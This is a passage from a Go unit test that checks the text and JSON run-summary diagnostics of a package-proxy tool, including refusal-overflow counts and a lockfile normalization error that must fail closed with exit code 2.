		t.Fatalf("expected explicit overflow event diagnostic:\n%s", textBuf.String())
	}
	jsonBuf.Reset()
	logRunSummaryJSON(logger, overflowSum, ctx, nil)
	rec = parseRunSummaryJSON(t, jsonBuf.String())
	if rec.RefusalOverflowEvents != 3 || rec.UnresolvedRefusals != 0 || rec.ExitCode != 2 {
		t.Fatalf("unexpected overflow JSON summary: %+v", rec)
	}

	// 4. Lockfile normalization error after child exit 0 must fail closed with exit 2
	// and surface cleanly in both text and JSON diagnostics.
	lockErr := fmt.Errorf("package-lock.json: cannot establish a portable registry binding")
	_, finalCode, finalErr = resolveRunExit(nil, nil, lockErr, proxy.RunSummary{}, RunCoverage{}, true, false)
	if finalCode != 2 || !asExitCode(finalErr, &ec) || ec.code != 2 {
		t.Fatalf("lockfile error: got final=%d err=%v, want exit 2", finalCode, finalErr)
	}
	textBuf.Reset()
	ctx.LockfileErr = lockErr
	ctx.ExitCode = finalCode
	printRunSummary(&textBuf, proxy.RunSummary{}, ctx, nil)
	for _, want := range []string{"Lockfile normalization failed", "cannot establish a portable registry binding", "Exiting 2"} {
		if !strings.Contains(textBuf.String(), want) {
			t.Fatalf("missing %q in text lockfile diagnostic:\n%s", want, textBuf.String())
		}
	}
	jsonBuf.Reset()
	logRunSummaryJSON(logger, proxy.RunSummary{}, ctx, nil)
	rec = parseRunSummaryJSON(t, jsonBuf.String())
	if rec.ExitCode != 2 || !strings.Contains(rec.LockfileError, "cannot establish a portable registry binding") {
		t.Fatalf("expected JSON lockfile_error and exit_code=2, got %+v", rec)
	}
}
